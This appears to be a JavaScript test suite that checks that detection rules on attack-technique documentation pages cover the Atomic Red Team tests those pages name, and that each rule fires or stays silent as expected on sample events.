describe("Atomic Red Team tests on the technique pages", () => {
  it("grades every test a page names", () => {
    const graded = new Set(CASES.map(([page, , guid]) => `${page} ${guid}`));
    for (const file of readdirSync(PAGES)) {
      const page = file.replace(/\.md$/, "");
      const fences = readFileSync(join(PAGES, file), "utf8").match(/```powershell\n[\s\S]*?```/g) ?? [];
      const named = fences.filter((f) => f.includes("-TestGuids")).flatMap((f) => f.match(/[\da-f]{8}(-[\da-f]{4}){3}-[\da-f]{12}/g) ?? []);
      for (const guid of named) if (!NOT_GRADED.has(guid)) expect(graded, `${page} names ${guid}`).toContain(`${page} ${guid}`);
    }
  });

  it.each([...CASES, ...COMMANDS])("%s: %s, test %s, alerts: %s", (page, title, _guid, alerts, event) => {
    // The fixed rule is the last block with this title
    const block = extractLiveBlocks(readFileSync(join(PAGES, `${page}.md`), "utf8"))
      .filter((b) => b.title === title)
      .at(-1)!;
    const pipelines = block.pipelines.filter((p) => !p.target).map((p) => resolveRuleAttributes(p.yaml, block.rule));
    const result = JSON.parse(evaluate(block.rule, JSON.stringify([event]), JSON.stringify(pipelines), JSON.stringify(block.filters)));
    expect(result.error ?? null).toBeNull();
    expect((result.matches ?? []).length > 0).toBe(alerts);
  });
});
